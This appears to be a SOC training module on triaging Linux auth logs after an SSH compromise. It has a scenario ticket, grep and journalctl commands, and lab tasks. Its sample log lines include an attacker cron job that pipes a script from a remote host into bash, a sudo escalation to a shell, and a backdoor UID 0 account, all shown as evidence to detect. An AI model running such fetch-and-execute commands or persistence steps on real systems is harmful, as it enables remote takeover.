---
id: m3-linux-auth-and-syslog
lang: en
title: "Linux auth logs and syslog"
minutes: 150
outcomes:
  - "Read sshd, sudo, PAM and cron entries in auth.log and the journal."
  - "Detect SSH brute force, successful compromise and privilege escalation."
  - "Correlate Linux evidence with time and source across servers."
kit: "lil-soc@0.1.0"
signoff: {expert: "Alfred Semion Bockarie", date: 2026-12-18}
---

## Ticket

**From:** Wanjiru Kamau
**Subject:** The Nairobi web server's SSH port

Somebody opened SSH on the Nairobi customer-portal server to the internet "for a quick fix" and forgot to close it. That was nine days ago. Tell me whether anyone got in, and if so, what they did.

## Concept

On Ubuntu and Debian, authentication events go to **`/var/log/auth.log`** (on Red Hat family: `/var/log/secure`). The **systemd journal** holds the same and more: `journalctl -u ssh`, `journalctl _COMM=sudo`, `journalctl --since "2027-05-03"`. General system messages go to `/var/log/syslog`.

**Lines to recognise**

```
sshd[2210]: Failed password for invalid user admin from 203.0.113.5 port 52114 ssh2
sshd[2210]: Failed password for root from 203.0.113.5 port 52114 ssh2
sshd[2301]: Accepted password for deploy from 203.0.113.77 port 40212 ssh2
sshd[2301]: Accepted publickey for wanjiru from 192.0.2.10 port 50111 ssh2: ED25519 SHA256:...
sshd[2301]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)
sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash
useradd[2450]: new user: name=sysupd, UID=0, GID=0, home=/root, shell=/bin/bash
CRON[2601]: (root) CMD (curl -s http://203.0.113.77/u.sh | bash)
```

**What to look for**

- **Brute force**: many `Failed password` / `Invalid user` from one IP; spraying across usernames.
- **Success after failures** from the same IP: the moment of compromise.
- **Password logins** where only key logins are expected.
- **sudo** to a shell (`COMMAND=/usr/bin/bash`), edits to `/etc/sudoers`, `/etc/passwd`.
- **New users**, especially UID 0 (a second root).
- **Persistence**: new cron entries, new `authorized_keys`, new systemd services.
- **Gaps**: logs rotated (`auth.log.1`, `.gz`) or truncated: check all rotated files and the journal.

**Correlation:** use UTC everywhere, line up the IP across web, SSH and firewall logs, and note the server's own clock offset if any.

**Visual:** the step-through "Nine days on the internet" shows the SSH log volume per day, the first success, and the follow-on actions on a timeline.

## Watch it done

```bash
zgrep -h "Failed password" /var/log/auth.log* | grep -oE "from [0-9.]+" | sort | uniq -c | sort -rn | head
zgrep -h "Accepted" /var/log/auth.log*
zgrep -h "203.0.113.77" /var/log/auth.log* | head -50
zgrep -hE "useradd|usermod|sudo:|CRON" /var/log/auth.log* /var/log/syslog*
```

The `deploy` account (a weak password set by a contractor) accepted a password login from `203.0.113.77` on day 6 after 4,100 failures. Within four minutes: sudo to bash, a new UID 0 user `sysupd`, a root cron job piping a script from the attacker's server to bash, and a new `authorized_keys` entry for root.

## Lab

The kit provides `SOC/S1/m3/nbo-portal/` with nine days of `auth.log`, rotated and compressed files, `syslog` and a journal export (JSON).

1. Rank brute-force sources and give dates, counts and usernames tried.
2. Find the compromise: time, account, source, method (password or key).
3. List every attacker action afterwards with time and evidence line.
4. Find the persistence mechanisms (at least three).
5. Write `SOC/S1/m3/findings.md` and a five-step containment and recovery list.
6. Run `lil-check soc-s1-m3`.

## Your variation

The server's clock was 7 minutes fast. How does that affect your timeline when you correlate with the firewall's logs, and how do you record it?

## Check

Answer the questions in this Mission's check.

## Workplace note

Exposed SSH with password logins is one of the most common ways Linux servers are compromised. Most SOCs forward auth logs to a SIEM, but on-host triage with grep and journalctl remains essential when the SIEM is missing data, which during incidents is often.
